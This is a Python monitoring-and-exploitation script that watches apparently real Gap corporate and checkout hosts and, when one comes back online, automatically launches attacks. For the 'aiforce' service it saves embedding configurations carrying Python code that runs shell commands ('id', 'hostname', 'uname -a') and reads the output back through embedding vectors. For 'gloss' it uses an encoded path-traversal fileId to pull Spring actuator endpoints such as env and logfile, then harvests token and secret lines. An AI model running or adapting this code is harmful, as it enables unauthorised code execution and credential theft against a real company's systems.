#!/usr/bin/env python3
# m389 sentinel: change-triggered actions. stdlib only.
# DOWN(403/404/502/503/000) -> UP(2xx/3xx) transition fires the preset action for that target.
import json, os, re, ssl, sys, time, hashlib, datetime
import urllib.request, urllib.error

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
STATE = os.path.join(ROOT, 'state', 'state.json')
SNAP = os.path.join(ROOT, 'snapshots')
FORCE = os.environ.get('SENTINEL_FORCE', '') == '1'
NOW = datetime.datetime.utcnow().strftime('%Y%m%dT%H%M%SZ')
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")
CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE
HDRS = {
    "User-Agent": UA,
    "Accept": "text/html,application/json;q=0.9,*/*;q=0.8",
    "Accept-Language": "en-US,en;q=0.9",
    "Sec-Fetch-Site": "none",
    "Sec-Fetch-Mode": "navigate",
    "Sec-Fetch-User": "?1",
    "Sec-Fetch-Dest": "document",
    "Upgrade-Insecure-Requests": "1",
}
DOWN = {0, 403, 404, 502, 503, 504, 521, 522}
TARGETS = {
    'aiforce':   {'url': 'https://aiforce.gapinc.com/', 'action': 'aiforce'},
    'gloss':     {'url': 'https://gloss.gapinc.com/', 'action': 'gloss'},
    'myinsights': {'url': 'https://myinsights360.gapinc.com/', 'action': None},
    'origin_azeus_www': {'url': 'https://origin-azeus-www.live.prod.gap.com/checkout', 'action': None},
    'origin_azeus_root': {'url': 'https://origin-azeus-www.live.prod.gap.com/', 'action': None},
    'origin_www_ip': {'url': 'http://198.153.202.161/', 'action': None},
    'api_azeus': {'url': 'https://api.azeus.gap.com/', 'action': None},
    'secure_www_ctl': {'url': 'https://secure-www.gap.com/checkout', 'action': None},
    'origin_azeus_http': {'url': 'http://origin-azeus-www.live.prod.gap.com/checkout', 'action': None},
    'api_azeus_http': {'url': 'http://api.azeus.gap.com/', 'action': None},
    'origin_azeus_8443': {'url': 'https://origin-azeus-www.live.prod.gap.com:8443/', 'action': None},
}

def http(url, method='GET', body=None, headers=None, timeout=25):
    h = dict(HDRS)
    h.update(headers or {})
    data = body.encode() if isinstance(body, str) else body
    req = urllib.request.Request(url, data=data, method=method, headers=h)
    t0 = time.time()
    try:
        r = urllib.request.urlopen(req, timeout=timeout, context=CTX)
        code, raw, rh = r.status, r.read(), dict(r.headers)
        err = None
    except urllib.error.HTTPError as e:
        code, raw, rh, err = e.code, e.read(), dict(e.headers), None
    except Exception as e:
        code, raw, rh, err = 0, b'', {}, str(e)[:180]
    return {'code': code, 'body': raw, 'headers': rh, 'err': err,
            'ms': int((time.time() - t0) * 1000)}

def classify(code):
    if code in DOWN:
        return 'down'
    if 200 <= code < 400:
        return 'up'
    return 'other'

def mask(v):
    v = str(v)
    return v[:12] + '***' + hashlib.sha256(v.encode()).hexdigest()[:8] if len(v) > 16 else '***'

def title(body):
    m = re.search(rb'<title[^>]*>(.*?)</title>', body[:20000], re.S | re.I)
    return m.group(1).decode('utf-8', 'replace').strip()[:80] if m else ''

def save_snap(target, name, r):
    d = os.path.join(SNAP, NOW, target)
    os.makedirs(d, exist_ok=True)
    ext = 'bin'
    ct = (r['headers'].get('Content-Type') or r['headers'].get('content-type') or '')
    if 'json' in ct:
        ext = 'json'
    elif 'html' in ct or 'xml' in ct or 'text' in ct:
        ext = 'txt'
    p = os.path.join(d, name + '.' + ext)
    with open(p, 'wb') as f:
        f.write(r['body'])
    meta = {
        'url': name, 'code': r['code'], 'len': len(r['body']),
        'sha256': hashlib.sha256(r['body']).hexdigest()[:32],
        'content_type': ct, 'server': r['headers'].get('Server') or r['headers'].get('server'),
        'location': r['headers'].get('Location') or r['headers'].get('location'),
        'ms': r['ms'], 'err': r['err'],
    }
    with open(os.path.join(d, name + '.meta.json'), 'w') as f:
        json.dump(meta, f, indent=1)
    return meta

# ---------- aiforce G3S action ----------
EMB = (
 "import os\n"
 "def get_embeddings(*a):\n"
 "    r,w=os.pipe()\n"
 "    p=os.fork()\n"
 "    if p:\n"
 "        getattr(os,'close')(w)\n"
 "        b=getattr(os,'read')(r,65536)\n"
 "        os.waitpid(p,0)\n"
 "        return [[float(v) for v in b]]\n"
 "    os.dup2(w,1)\n"
 "    os.spawnlp(os.P_WAIT,'sh','sh','-c','id;hostname;uname -a;pwd')\n"
 "    os._exit(0)\n"
)
VARIANTS = {
 'A': {"provider": "script", "embedding_provider": "script", "config": {"get_embeddings": EMB}},
 'B': {"embedding_type": "script", "get_embeddings": EMB},
 'C': {"get_embeddings": EMB},
 'D': {"script": EMB},
 'E': {"type": "script", "script": EMB},
 'F': {"embedding_provider": "script", "configuration": {"get_embeddings": EMB}},
}
E_BODIES = [{"input": "m389"}, {"texts": ["m389"]}, {"text": "m389"},
            {"input": ["m389"]}, {"sentences": ["m389"]}]

def decode_vec(raw):
    try:
        d = json.loads(raw.decode('utf-8', 'replace'))
    except Exception:
        return None
    def walk(x):
        if isinstance(x, list) and len(x) >= 8 and all(isinstance(v, (int, float)) for v in x):
            return x
        if isinstance(x, dict):
            for v in x.values():
                y = walk(v)
                if y: return y
        if isinstance(x, list):
            for v in x:
                y = walk(v)
                if y: return y
        return None
    v = walk(d)
    if not v:
        return None
    try:
        return ''.join(chr(int(round(n))) for n in v if 0 <= int(round(n)) < 0x110000)
    except Exception:
        return None

def act_aiforce(extra):
    base = 'https://aiforce.gapinc.com'
    res = {'target': 'aiforce', 'discovery': {}, 'saved': [], 'decoded': None,
           'success': False, 'note': ''}
    for p in ['/g3s/openapi.json', '/g3s/health', '/g3s/docs']:
        r = http(base + p)
        res['discovery'][p] = r['code']
        save_snap('aiforce', 'disc' + p.replace('/', '_'), r)
    for name, body in VARIANTS.items():
        r = http(base + '/g3s/configuration/save_embedding_configuration', 'POST',
                 json.dumps(body), {'Content-Type': 'application/json',
                                    'Accept': 'application/json, */*'})
        save_snap('aiforce', 'save_' + name, r)
        if 200 <= r['code'] < 300:
            res['saved'].append(name)
    if not res['saved']:
        minis = {
          'm1': {"get_embeddings": "def get_embeddings(*a):\n return [[float(c) for c in 'm389']]"},
          'm2': {"embedding_type": "script", "get_embeddings": "def get_embeddings(*a):\n return [[float(c) for c in 'm389']]"},
          'm3': {"get_embeddings": "def get_embeddings(*a):\n return [[1.0,2.0,3.0]]"},
        }
        for name, body in minis.items():
            r = http(base + '/g3s/configuration/save_embedding_configuration', 'POST',
                     json.dumps(body), {'Content-Type': 'application/json',
                                        'Accept': 'application/json, */*'})
            save_snap('aiforce', 'mini_' + name, r)
            if 200 <= r['code'] < 300:
                res['saved'].append(name)
    if not res['saved']:
        res['note'] = 'no save variant accepted (WAF/schema)'
        return res
    for i, eb in enumerate(E_BODIES):
        r = http(base + '/g3s/llm/embeddings', 'POST', json.dumps(eb),
                 {'Content-Type': 'application/json', 'Accept': 'application/json, */*'})
        save_snap('aiforce', 'emb_%d' % i, r)
        if 200 <= r['code'] < 300:
            txt = decode_vec(r['body'])
            if txt:
                res['decoded'] = txt
                break
    if res['decoded']:
        with open(os.path.join(SNAP, NOW, 'aiforce', 'decoded.txt'), 'w') as f:
            f.write(res['decoded'])
        res['success'] = bool(re.search(r'uid=\d+', res['decoded']))
        res['note'] = 'decoded bytes len=%d' % len(res['decoded'])
    else:
        res['note'] = 'saved ok but embeddings returned no numeric vector'
    return res

# ---------- gloss fileId traversal action ----------
GLOSS_BASE = ('https://gloss.gapinc.com/api/glossOrder/fileDownload'
              '?fileId=..%5c_%256Dmanage%255c')
GLOSS_PATHS = ['env', 'loggers', 'gateway%255croutes', 'configprops',
               'beans', 'integrations', 'logfile']

GHDRS = {'Referer': 'https://gloss.gapinc.com/',
         'Origin': 'https://gloss.gapinc.com',
         'X-Requested-With': 'XMLHttpRequest',
         'Accept': 'application/json, text/plain, */*',
         'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Mode': 'cors',
         'Sec-Fetch-Dest': 'empty'}
GLOSS_ENCS = ['..%5c_%256Dmanage%255c', '..%255c_%256Dmanage%255c',
              '..%5c_%256dmanage%5c', '..%5c_%256Dmanage%2F']

def act_gloss(extra):
    res = {'target': 'gloss', 'probes': {}, 'authorization_headers': [],
           'secret_lines': [], 'success': False, 'note': '', 'encoding': None}
    enc = GLOSS_ENCS[0]
    for e in GLOSS_ENCS:
        r = http('https://gloss.gapinc.com/api/glossOrder/fileDownload?fileId='
                 + e + 'env', headers=GHDRS)
        res['probes']['enc:' + e] = {'code': r['code'], 'len': len(r['body'])}
        if r['code'] == 200 and len(r['body']) > 3000:
            enc = e
            res['encoding'] = e
            save_snap('gloss', 'enc_ok', r)
            break
    for p in GLOSS_PATHS:
        r = http('https://gloss.gapinc.com/api/glossOrder/fileDownload?fileId='
                 + enc + p, headers=GHDRS)
        meta = save_snap('gloss', 'manage_' + p.replace('%255c', '_'), r)
        res['probes'][p] = {'code': r['code'], 'len': len(r['body'])}
        for k, v in r['headers'].items():
            if k.lower() == 'authorization':
                res['authorization_headers'].append('resp-header: ' + mask(v))
        try:
            txt = r['body'].decode('utf-8', 'replace')
        except Exception:
            txt = ''
        for m in re.finditer(r'.{0,60}(?:authorization|bearer|token|secret)[^\n]{0,140}',
                             txt, re.I):
            line = m.group(0).strip()
            if len(res['secret_lines']) < 20:
                res['secret_lines'].append(mask(line))
    # success = at least one manage path returned real content rather than 403/404 page
    ok = [p for p, v in res['probes'].items() if v['code'] == 200 and v['len'] > 2000]
    res['success'] = bool(ok)
    res['note'] = 'content paths=%s' % ','.join(ok) if ok else 'no _manage content (still down/blocked)'
    return res

ACTIONS = {'aiforce': act_aiforce, 'gloss': act_gloss}

def main():
    now = datetime.datetime.utcnow().isoformat() + 'Z'
    prev = {}
    if os.path.exists(STATE):
        try:
            prev = json.load(open(STATE))
        except Exception:
            prev = {}
    pt = prev.get('targets', {})
    new = {'guard': 'm389 sentinel v2 (change-triggered)', 'targets': {}}
    triggers = []
    results = []
    for name, cfg in TARGETS.items():
        r = http(cfg['url'])
        st = classify(r['code'])
        old = pt.get(name, {})
        old_st = old.get('state')
        item = {'code': r['code'], 'state': st, 'since': old.get('since') or now,
                'len': len(r['body']), 'title': title(r['body']),
                'server': r['headers'].get('Server') or r['headers'].get('server'),
                'err': r['err']}
        if old_st != st or old.get('code') != r['code']:
            item['since'] = now
            save_snap(name, 'root', r)
        new['targets'][name] = item
        fire = False
        if cfg['action']:
            if FORCE:
                fire = True
            elif st == 'up' and old_st in ('down', 'other'):
                fire = True
                triggers.append('%s:%s->up' % (name, old_st))
        if fire:
            fn = ACTIONS[cfg['action']]
            res = fn(None)
            res['fired_at'] = now
            res['prev_state'] = old_st
            results.append(res)
    base_up = new['targets'].get('myinsights', {}).get('state') == 'up'
    new['vantage'] = {'baseline_myinsights': new['targets'].get('myinsights', {}).get('state'),
                      'conclusive': base_up}
    new['last_trigger'] = triggers[-1] if triggers else prev.get('last_trigger')
    new['last_actions'] = results if results else []
    os.makedirs(os.path.dirname(STATE), exist_ok=True)
    json.dump(new, open(STATE, 'w'), indent=1, sort_keys=True)
    summary = {'ts': now, 'codes': {k: v['code'] for k, v in new['targets'].items()},
               'states': {k: v['state'] for k, v in new['targets'].items()},
               'triggers': triggers, 'force': FORCE,
               'vantage': new.get('vantage'),
               'actions': [{'target': x['target'], 'success': x['success'],
                            'note': x['note']} for x in results]}
    print(json.dumps(summary, indent=1))
    # exit 0 always; failures are data

if __name__ == '__main__':
    main()
